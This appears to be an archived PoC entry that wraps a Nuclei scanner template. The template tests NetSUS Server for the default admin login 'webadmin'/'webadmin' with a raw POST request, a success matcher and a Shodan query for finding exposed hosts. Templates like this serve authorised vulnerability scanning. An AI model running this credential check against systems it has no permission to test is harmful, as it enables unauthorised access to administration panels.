---
title: 'netsus-default-login: NetSUS Server Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NetSUS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netsus/netsus-default-login.yaml
biupoc_url: https://poc.biu.life/ti/zIZ5JIXYv3pw19lPirwhlIea4CNXai1AFi1gEVuB5B87inIB2aO6DBzz10bpq6PfL4bNUQ_wWW0JDGUtGK9go3Gz
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/netsus/netsus-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/netsus-server-default-login_24309
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.5
---

# netsus-default-login: NetSUS Server Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zIZ5JIXYv3pw19lPirwhlIea4CNXai1AFi1gEVuB5B87inIB2aO6DBzz10bpq6PfL4bNUQ_wWW0JDGUtGK9go3Gz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NetSUS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NetSUS Server default admin credentials were discovered.

## PoC

```yaml
id: netsus-default-login

info:
  name: NetSUS Server Default Login
  author: princechaddha
  severity: high
  description: NetSUS Server default admin credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
    shodan-query: http.title:"NetSUS Server Login"
  tags: netsus,default-login,vuln

http:
  - raw:
      - |
        POST /webadmin/index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        loginwith=suslogin&username={{username}}&password={{password}}&submit=

    attack: pitchfork
    payloads:
      username:
        - webadmin
      password:
        - webadmin

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Location: dashboard.php'
          - 'PHPSESSID='
        condition: and

      - type: status
        status:
          - 302
# digest: 4a0a0047304502201e917ff80af92fa4a3e68b0d65abeebf44ddd79c148afdfa79b169b4b96088d8022100ec70e6c5859cfccdd80201c42a42d1b4647bd51cb85f7902238be7b557e211d5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netsus-default-login-netsus-server-default-login.yaml`](../../pocs/2025/2025_netsus-default-login-netsus-server-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netsus/netsus-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/netsus/netsus-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/netsus-server-default-login_24309
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.5
